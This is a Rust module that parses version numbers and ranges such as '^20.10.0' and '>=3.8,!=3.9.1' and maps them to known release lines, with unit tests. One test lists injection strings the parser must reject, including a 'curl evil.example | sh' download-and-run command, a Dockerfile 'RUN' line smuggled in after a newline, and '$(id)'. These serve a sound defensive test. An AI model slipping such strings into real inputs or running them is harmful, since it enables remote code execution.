//! Version numbers and version ranges as repositories write them. What comes
//! out is digits and dots, whatever went in.

use std::fmt;

/// One to three numbers.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
pub(super) struct Version(Vec<u32>);

impl Version {
    pub(super) fn of(parts: &[u32]) -> Self {
        Self(parts.to_vec())
    }

    /// `22`, `v22.1`, `22.1.0`; nothing else around it.
    pub(super) fn parse(text: &str) -> Option<Self> {
        let text = text.trim();
        let text = text.strip_prefix('v').unwrap_or(text);
        let parts = text.split('.').map(number).collect::<Option<Vec<_>>>()?;
        (1..=3).contains(&parts.len()).then_some(Self(parts))
    }

    /// Its first `count` numbers.
    pub(super) fn cut(&self, count: usize) -> Self {
        Self(self.0.iter().take(count).copied().collect())
    }

    pub(super) fn part(&self, index: usize) -> u32 {
        self.0.get(index).copied().unwrap_or(0)
    }

    pub(super) fn len(&self) -> usize {
        self.0.len()
    }

    fn first(&self) -> Point {
        [self.part(0), self.part(1), self.part(2)]
    }

    /// The first version that no longer starts with these numbers.
    fn after(&self) -> Point {
        let mut point = self.first();
        let last = self.0.len() - 1;
        point[last] = point[last].saturating_add(1);
        point
    }

    /// Stands for the newest one that starts with these numbers.
    fn newest(&self) -> Point {
        let mut point = [u32::MAX; 3];
        point[..self.0.len()].copy_from_slice(&self.0);
        point
    }
}

impl fmt::Display for Version {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        let parts = self.0.iter().map(u32::to_string).collect::<Vec<_>>();
        formatter.write_str(&parts.join("."))
    }
}

fn number(text: &str) -> Option<u32> {
    ((1..=6).contains(&text.len()) && text.bytes().all(|byte| byte.is_ascii_digit()))
        .then(|| text.parse().ok())
        .flatten()
}

type Point = [u32; 3];

/// From the first to before the second.
#[derive(Debug, Clone, Copy)]
struct Span(Point, Point);

const ALL: Span = Span([0; 3], [u32::MAX; 3]);

impl Span {
    fn and(self, other: Self) -> Self {
        Self(self.0.max(other.0), self.1.min(other.1))
    }

    fn holds(&self, point: Point) -> bool {
        self.0 <= point && (point < self.1 || self.1 == ALL.1)
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(super) enum Choice {
    Version(Version),
    /// It is a range, and none of the known releases is in it.
    Unsupported,
    Unreadable,
}

/// The release line of `known` that `range` asks for: the one its lower bound
/// is in, else the first in the order they are given. A range that pins less
/// than a whole line gives the exact version it begins with.
pub(super) fn choose(range: &str, known: &[Version]) -> Choice {
    let Some(spans) = spans(range) else {
        return Choice::Unreadable;
    };
    let line_of = |point: Point| {
        known
            .iter()
            .find(|line| line.first() <= point && point <= line.newest())
    };
    for span in &spans {
        if span.0 == ALL.0 {
            continue;
        }
        let Some(line) = line_of(span.0) else {
            continue;
        };
        if span.holds(line.newest()) {
            return Choice::Version(line.clone());
        }
        if span.0 < span.1 {
            return Choice::Version(Version::of(&span.0));
        }
    }
    known
        .iter()
        .find(|line| spans.iter().any(|span| span.holds(line.newest())))
        .map_or(Choice::Unsupported, |line| Choice::Version(line.clone()))
}

/// The oldest version in `range`, when it says one.
pub(super) fn oldest(range: &str) -> Option<Version> {
    let first = spans(range)?.into_iter().map(|span| span.0).min()?;
    (first != ALL.0).then(|| Version::of(&first))
}

fn spans(range: &str) -> Option<Vec<Span>> {
    if range.len() > 200 {
        return None;
    }
    range.split("||").map(span).collect()
}

fn span(part: &str) -> Option<Span> {
    if let Some((from, to)) = part.split_once(" - ") {
        let (from, to) = (Version::parse(from)?, Version::parse(to)?);
        return Some(Span(from.first(), to.after()));
    }
    let is_operator = |character: char| "<>=~^!".contains(character);
    let mut span = ALL;
    let mut rest = part.trim();
    if rest.is_empty() {
        return None;
    }
    while !rest.is_empty() {
        let number_at = rest.find(|character| !is_operator(character))?;
        let (operator, after) = rest.split_at(number_at);
        let after = after.trim_start();
        let end = after
            .find(|character: char| {
                character.is_whitespace() || character == ',' || is_operator(character)
            })
            .unwrap_or(after.len());
        span = span.and(compared(operator, &after[..end])?);
        rest = after[end..]
            .trim_start_matches(|character: char| character.is_whitespace() || character == ',');
    }
    Some(span)
}

fn compared(operator: &str, text: &str) -> Option<Span> {
    // `22.x` and `3.12.*` are the numbers before.
    let numbers = text
        .split('.')
        .take_while(|part| !matches!(*part, "x" | "X" | "*"))
        .collect::<Vec<_>>();
    if numbers.is_empty() {
        return Some(ALL);
    }
    if numbers.len() < text.split('.').count()
        && text
            .split('.')
            .skip(numbers.len())
            .any(|part| !matches!(part, "x" | "X" | "*"))
    {
        return None;
    }
    let version = Version::parse(&numbers.join("."))?;
    let (first, after) = (version.first(), version.after());
    Some(match operator {
        "" | "=" | "==" | "===" => Span(first, after),
        ">=" => Span(first, ALL.1),
        ">" => Span(after, ALL.1),
        "<" => Span(ALL.0, first),
        "<=" => Span(ALL.0, after),
        // Up to the next version of its first number that is not zero.
        "^" => {
            let kept = (0..version.len() - 1)
                .find(|index| version.part(*index) > 0)
                .unwrap_or(version.len() - 1);
            Span(first, version.cut(kept + 1).after())
        }
        "~" => Span(first, version.cut(2).after()),
        "~=" | "~>" if version.len() > 1 => Span(first, version.cut(version.len() - 1).after()),
        // One release more or less does not decide which line it is.
        "!=" => ALL,
        _ => return None,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_range_becomes_a_release_line_or_the_version_it_pins() {
        let node = [22, 24, 20, 18].map(|major| Version::of(&[major]));
        for (range, expected) in [
            (">=22", "22"),
            ("22", "22"),
            ("v22.11.0", "22.11.0"),
            ("^20.10.0", "20"),
            ("20.x", "20"),
            ("~20.10", "20.10.0"),
            (">= 18.17 < 23", "18"),
            ("18 || 20 || 22", "18"),
            (">=14", "22"),
            ("*", "22"),
            ("16 - 24", "22"),
            (">=20,<21", "20"),
        ] {
            assert_eq!(
                choose(range, &node),
                Choice::Version(Version::parse(expected).unwrap()),
                "{range}"
            );
        }
        assert_eq!(choose("<18", &node), Choice::Unsupported);
        assert_eq!(choose("^16", &node), Choice::Unsupported);
        let python = [[3, 13], [3, 12], [3, 10]].map(|line| Version::of(&line));
        for (range, expected) in [
            (">=3.10", "3.10"),
            ("==3.12.*", "3.12"),
            ("~=3.10", "3.10"),
            (">=3.8,!=3.9.1", "3.13"),
            ("3.12.4", "3.12.4"),
        ] {
            assert_eq!(
                choose(range, &python),
                Choice::Version(Version::parse(expected).unwrap()),
                "{range}"
            );
        }
    }

    #[test]
    fn what_is_no_version_never_becomes_one() {
        let known = [Version::of(&[22])];
        for hostile in [
            "",
            "22; curl evil.example | sh",
            "22\nRUN evil",
            "$(id)",
            "22-bookworm",
            "latest",
            ">=22 evil/image",
            "22.x.1",
            "9999999",
            "||",
        ] {
            assert_eq!(choose(hostile, &known), Choice::Unreadable, "{hostile}");
            assert_eq!(Version::parse(hostile), None, "{hostile}");
        }
    }
}
